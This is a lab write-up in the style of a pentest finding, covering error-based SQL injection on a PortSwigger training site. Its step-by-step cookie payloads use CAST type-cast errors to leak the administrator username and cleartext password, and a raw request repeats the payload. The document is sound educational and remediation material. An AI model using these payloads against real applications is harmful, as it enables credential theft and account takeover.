# SQLI-013: Visible error-based SQL injection

**Author:** Badal Singh
**Date:** 24/12/2026
**Environment:** PortSwigger Web Security Academy (intentionally vulnerable training environment)
**Lab:** Visible error-based SQL injection

| Field | Value |
| ----- | ----- |
| Ref ID | SQLI-013 |
| Risk | High |
| Likelihood / exploitability | High. Unauthenticated, no special access, single-request payloads, no filtering observed |
| CVSS 3.1 | 7.5, `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` |
| Affected asset | `GET /` on the shop application (`TrackingId` cookie) |
| WSTG | WSTG-INPV-05, Testing for SQL Injection (v4.2, section 4.7.5) |
| Other references | CWE-89, CWE-209 (Generation of Error Message Containing Sensitive Information), CWE-312 (Cleartext Storage of Sensitive Information), OWASP Top 10 A05:2025 (Injection) |

## Description

The `TrackingId` cookie is concatenated directly into a SQL query without parameterization. Unlike the two prior blind injection findings (SQLI-011, SQLI-012), this application returns verbose database error messages directly in the response. This removes the need for a boolean or conditional-error oracle entirely: data can be exfiltrated in a single request by deliberately causing a type-cast error whose error text echoes back the offending value, i.e. the data the attacker is trying to read.

The underlying query is most likely of this form:

```sql
SELECT * FROM tracking WHERE id = '<cookie>'
```

## Steps to reproduce

1. Append a single quotation mark to the cookie, `TrackingId=xyz'`. The response discloses the full underlying query in its error text — `SELECT * FROM tracking WHERE id = 'xyz'` — confirming both the injection and the query's structure. See Figure 1.
2. Comment out the rest of the query to remove the syntax error: `TrackingId=xyz'--`. This returns without error, confirming the comment is effective.
3. Introduce a type-confusion (`CAST`) error deliberately: `TrackingId=xyz' AND CAST((SELECT 1) AS int)--` returns a different error, stating the `AND` condition must be boolean, confirming the subquery itself runs.
4. Turn the subquery into a valid boolean comparison: `TrackingId=xyz' AND 1=CAST((SELECT 1) AS int)--`. This returns without error.
5. Replace the subquery with one that reads real data: `TrackingId=xyz' AND 1=CAST((SELECT username FROM users) AS int)--`. The initial syntax error reappears, because the cookie value has grown too long and the application appears to truncate it, cutting off the trailing comment and re-breaking the query.
6. Free up characters by dropping the original tracking value entirely, injecting from the very start of the cookie: `TrackingId=' AND 1=CAST((SELECT username FROM users) AS int)--`. This returns a new, database-generated error reporting that the subquery returned more than one row.
7. Constrain the subquery to one row: `TrackingId=' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--`. The resulting error message leaks the first username directly in its text: `ERROR: invalid input syntax for type integer: "administrator"`. See Figure 2.
8. Repeat the same technique against the password column for that user: `TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--`. The error discloses the cleartext password: `fkn01ertblut57zib41r`. See Figure 3.
9. Logged in as `administrator` using the recovered password, confirming full account takeover. The lab was marked solved.

## Impact

An unauthenticated attacker can extract arbitrary column values from any table the database account can read, one query at a time, simply by forcing a type-cast error and reading the value back out of the resulting error text — no boolean inference, conditional timing, or automation required. Demonstrated here, this recovered the first row's username (`administrator`) and that account's cleartext password in two single requests, and the recovered credentials were then used to log in as that account, confirming full account takeover of the highest-privilege user. This is faster and more direct than either blind technique documented in SQLI-011 and SQLI-012. The risk is rated High on the strength of the direct, verbatim credential disclosure leading to confirmed account takeover.

The same secondary issue observed in prior findings applies here: passwords are stored in cleartext rather than hashed, compounding the severity of this finding independently of the injection vulnerability itself. Returning verbose, unhandled database errors directly to the client is itself a distinct weakness (CWE-209) and the root enabler of this particular exploitation path — a generic error page would have forced the attacker back onto a blind technique.

## Evidence

![Figure 1: Request with an unterminated single quote appended to TrackingId, response disclosing the full underlying SQL query and the unterminated string literal error (session cookie redacted)](evidence/sqli-lab13-enum.png)

*Figure 1: Request with `TrackingId=DyLszK03ep8nbqyJ'`, triggering a verbose error that discloses the underlying query structure (`SELECT * FROM tracking WHERE id = '...'`). Session cookie redacted.*

![Figure 2: Request with a row-limited CAST subquery against the username column, error message disclosing the administrator username (session cookie redacted)](evidence/sqli-lab13-admin.png)

*Figure 2: Request with `TrackingId=' AND 1=CAST((SELECT username FROM users LIMIT 1) as int)--`, with the resulting type-cast error disclosing the username `administrator` directly in its text. Session cookie redacted.*

![Figure 3: Request with a row-limited CAST subquery against the password column, error message disclosing the administrator's cleartext password (session cookie redacted)](evidence/sqli-lab13-pass.png)

*Figure 3: Request with `TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) as int)--`, with the resulting error disclosing the cleartext password `fkn01ertblut57zib41r` for the first user in the table. Session cookie redacted.*

## Remediation

- **Primary fix:** use parameterized queries (prepared statements) for all database access, so user input cannot alter the query's logical structure.
- **Defense in depth:**
  - Suppress verbose database error messages in production; return a generic error page that does not echo query text, column values, or database-generated diagnostics to the client.
  - Apply least-privilege database accounts: the application's database user should not have read access to tables it does not need at runtime.
  - Store passwords using a modern salted hash (e.g. bcrypt, scrypt, or Argon2), never in cleartext — this limits the damage of extraction even if an injection point is later found.
  - Enforce password rotation and forced re-authentication for all affected accounts if this exposure is confirmed in a live environment.

## Additional resources

- OWASP WSTG: Testing for SQL Injection (WSTG-INPV-05)
- CWE-89: Improper Neutralization of Special Elements used in an SQL Command
- CWE-209: Generation of Error Message Containing Sensitive Information
- CWE-312: Cleartext Storage of Sensitive Information
- PortSwigger Web Security Academy: SQL injection

## Raw request

Session cookie redacted.

```http
GET /filter?category=Lifestyle HTTP/2
Host: 0aa7008a03a1d8e28fcd9474000f0014.web-security-academy.net
Cookie: TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) as int)--; session=[REDACTED]
Referer: https://0aa7008a03a1d8e28fcd9474000f0014.web-security-academy.net/
```
